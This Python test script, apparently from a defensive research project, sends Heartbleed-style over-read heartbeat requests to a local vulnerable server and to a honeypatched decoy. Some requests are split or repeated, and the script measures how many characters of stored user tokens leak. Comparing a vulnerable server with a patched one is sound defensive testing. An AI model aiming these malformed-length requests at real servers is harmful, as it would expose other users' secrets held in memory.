"""
scenarios.py - 추가 검증 사례 실행 도구

한 번의 요청으로 표현할 수 없는 사례(요청 분할, 반복, 연결 유지 등)를 취약 서버(vuln)와
허니패치 서버(honey)에 같은 입력으로 실행하고 결과를 출력한다

사용법 (저장소 루트에서 실행)
  python3 tests/scenarios.py                전체 실행
  python3 tests/scenarios.py A1 A7 C3       일부만 실행
  python3 tests/scenarios.py --skip-ttl     A10(31초 대기) 제외

사례 번호는 보고서의 추가 검증 사례 표와 같다
"""
import os
import socket
import statistics
import struct
import subprocess
import sys
import time
from contextlib import ExitStack

ROOT = os.getcwd()
sys.path.insert(0, os.path.join(ROOT, "tests"))
import client  # noqa: E402
from run_cases import Server, load_victim_tokens  # noqa: E402

TOK = load_victim_tokens()
ALICE = TOK["alice"]
_port = [9300]


def port():
    _port[0] += 1
    return _port[0]


def show(data, n=30):
    text = "".join(chr(b) if 32 <= b < 127 else "." for b in data[:n])
    return text + ("..." if len(data) > n else "")


# 응답에 들어 있는 토큰의 가장 긴 연속 부분 문자열 길이
def longest_match(data, tok):
    best = 0
    for i in range(len(tok)):
        j = i + best + 1
        while j <= len(tok) and tok[i:j] in data:
            best = j - i
            j += 1
    return best

# alice, bob 토큰이 응답에 몇 글자까지 노출됐는지
def leak_report(data):
    a = longest_match(data, TOK["alice"])
    b = longest_match(data, TOK["bob"])
    return f"alice {a}/24자, bob {b}/24자"

# 새 연결로 요청 하나 보내기
def request(p, L, payload):
    try:
        st, d, _ = client.heartbeat(p, L, payload)
        return st, d
    except Exception as e:  # noqa: BLE001
        return None, type(e).__name__


def status(st):
    return {0: "OK", 1: "ERROR", None: "연결 실패"}[st]

# vuln, honey 두 서버에 같은 함수를 실행한다
def both(fn):
    for name in ("vuln", "honey"):
        p = port()
        with Server(name, p) as s:
            fn(name, p, s)

# 검증 사례
# A1  L=47, P=ABCD : 토큰 23자 노출
def a1():
    
    def f(name, p, s):
        st, d = request(p, 47, "ABCD")
        print(f"  {name:6s} {status(st)}, {len(d)}바이트 | 노출: {leak_report(d)}")
    both(f)

# A2  L=1, P 없음
def a2():
    def f(name, p, s):
        st, d = request(p, 1, "")
        print(f"  {name:6s} {status(st)}, {len(d)}바이트, 포크 {s.fork_count()}회")
    both(f)


# A3  L=4, P=17바이트 (payload 상한 초과)
def a3():
    def f(name, p, s):
        st, d = request(p, 4, "A" * 17)
        print(f"  {name:6s} {status(st)}, {len(d)}바이트, 포크 {s.fork_count()}회")
    both(f)


# A4  L=144, P=ABCD (메모리 영역 전체)
def a4():
    def f(name, p, s):
        st, d = request(p, 144, "ABCD")
        print(f"  {name:6s} {status(st)}, {len(d)}바이트 | 노출: {leak_report(d)} | "
              f"이름 alice={b'alice' in d}, bob={b'bob' in d}")
    both(f)

# A5  헤더 2바이트를 먼저 보내고 0.3초 뒤 나머지 (L=4, P=ABCD)
def a5():
    def f(name, p, s):
        c = client.connect(p)
        req = struct.pack(">HH", 2 + 4, 4) + b"ABCD"
        c.sendall(req[:2])
        time.sleep(0.3)
        c.sendall(req[2:])
        st, n = struct.unpack(">BH", client._recv_exact(c, 3))
        d = client._recv_exact(c, n)
        c.close()
        print(f"  {name:6s} {status(st)}, {len(d)}바이트 \"{show(d)}\"")
    both(f)

# A6  payload에 NUL·비ASCII 바이트 (4바이트, L=4)
def a6():
    def f(name, p, s):
        for P in (b"A\x00B\x00", bytes([0xff, 0xfe, 0x80, 0x81])):
            c = client.connect(p)
            c.sendall(struct.pack(">HH", 2 + len(P), len(P)) + P)
            st, n = struct.unpack(">BH", client._recv_exact(c, 3))
            d = client._recv_exact(c, n)
            c.close()
            print(f"  {name:6s} payload {P!r}: {status(st)}, 에코 일치={d == P}")
    both(f)

# A7  새 연결로 같은 공격 3회 (L=64): alice 토큰 자리(24~47바이트) 비교
def a7():
    def f(name, p, s):
        vals = []
        for _ in range(3):
            st, d = request(p, 64, "ABCD")
            vals.append(d[24:48])
        for v in vals:
            print(f"  {name:6s} {v.decode(errors='replace')}")
        print(f"         -> {'3회 모두 같음' if len(set(vals)) == 1 else '매번 다름'}, "
              f"진짜 토큰과 같음={ALICE in vals}")
    both(f)

# A8  같은 연결에서 정상 -> 공격 -> 정상 -> 공격
def a8():
    def f(name, p, s):
        c = client.connect(p)
        rs = [client.send_heartbeat(c, L, "ABCD") for L in (4, 64, 4, 64)]
        c.close()
        print(f"  {name:6s} 상태 {[status(r[0]) for r in rs]}, 길이 {[len(r[1]) for r in rs]}, "
              f"포크 {s.fork_count()}회, 두 공격 응답 동일={rs[1][1] == rs[3][1]}")
    both(f)

# A9  공격 연결 30개를 끊지 않고 유지
def a9():
    for name in ("vuln", "honey"):
        p = port()
        with Server(name, p) as s:
            socks, done = [], 0
            for i in range(30):
                c = client.connect(p, timeout=1.0)
                socks.append(c)
                try:
                    client.send_heartbeat(c, 64, "ABCD")
                    done += 1
                except socket.timeout:
                    print(f"  {name:6s} {i + 1}번째 연결에서 응답 없음(대기), 앞의 {done}개만 처리")
                    break
            else:
                time.sleep(0.5)
                n = int(subprocess.run(["pgrep", "-c", "-P", str(s.proc.pid)],
                                       capture_output=True, text=True).stdout.strip() or 0)
                print(f"  {name:6s} 30개 모두 처리, 살아 있는 decoy 자식 프로세스 {n}개")
            try:
                c = client.connect(p, timeout=1.5)
                st, d = client.send_heartbeat(c, 4, "PING")
                print(f"         정상 요청: {'성공' if d == b'PING' else '이상 응답'}")
                c.close()
            except socket.timeout:
                print("         정상 요청: 응답 없음(대기)")
            for c in socks:
                c.close()

# A10  공격 후 같은 연결을 31초 유지하고 요청
def a10():
    with ExitStack() as stack:
        conns = {}
        for name in ("vuln", "honey"):
            p = port()
            stack.enter_context(Server(name, p))
            c = client.connect(p, timeout=3.0)
            client.send_heartbeat(c, 64, "ABCD")
            conns[name] = c
        print("  (31초 대기 중...)", flush=True)
        time.sleep(31)
        for name, c in conns.items():
            try:
                client.send_heartbeat(c, 4, "ABCD")
                res = "연결 유지, 응답함"
            except Exception as e:  # noqa: BLE001
                res = f"연결 끊김({type(e).__name__})"
            print(f"  {name:6s} {res}")
            c.close()

# A11  응답 시간 (새 연결 1회 왕복, 100회 중앙값)
def a11():
    def f(name, p, s):
        atk = [client.heartbeat(p, 64, "ABCD")[2] * 1000 for _ in range(100)]
        nor = [client.heartbeat(p, 4, "ABCD")[2] * 1000 for _ in range(100)]
        print(f"  {name:6s} 공격(L=64) {statistics.median(atk):.3f} ms | 정상(L=4) {statistics.median(nor):.3f} ms")
    both(f)

# C3  공격 연결을 유지한 채 새 연결로 정상 요청(PING)
def c3():
    def f(name, p, s):
        a = client.connect(p)
        client.send_heartbeat(a, 64, "ABCD")
        b = client.connect(p, timeout=1.5)
        try:
            st, d = client.send_heartbeat(b, 4, "PING")
            res = "즉시 응답" if d == b"PING" else "이상 응답"
        except socket.timeout:
            res = "응답 없음(대기)"
        a.close()
        b.close()
        print(f"  {name:6s} {res}")
    both(f)


CASES = [("A1", a1), ("A2", a2), ("A3", a3), ("A4", a4), ("A5", a5), ("A6", a6), ("A7", a7),
         ("A8", a8), ("A9", a9), ("A10", a10), ("A11", a11), ("C3", c3)]

def main():
    args = sys.argv[1:]
    skip_ttl = "--skip-ttl" in args
    keys = [a for a in args if not a.startswith("--")]
    print(f"실행 시각: {time.strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"gcc: {subprocess.run(['gcc', '--version'], capture_output=True, text=True).stdout.splitlines()[0]}")
    for key, fn in CASES:
        if keys and key not in keys:
            continue
        if key == "A10" and skip_ttl:
            continue
        doc = (fn.__doc__ or "").strip()
        print(f"\n[{key}] {doc.split(key, 1)[-1].strip() if doc else ''}")
        fn()


if __name__ == "__main__":
    main()
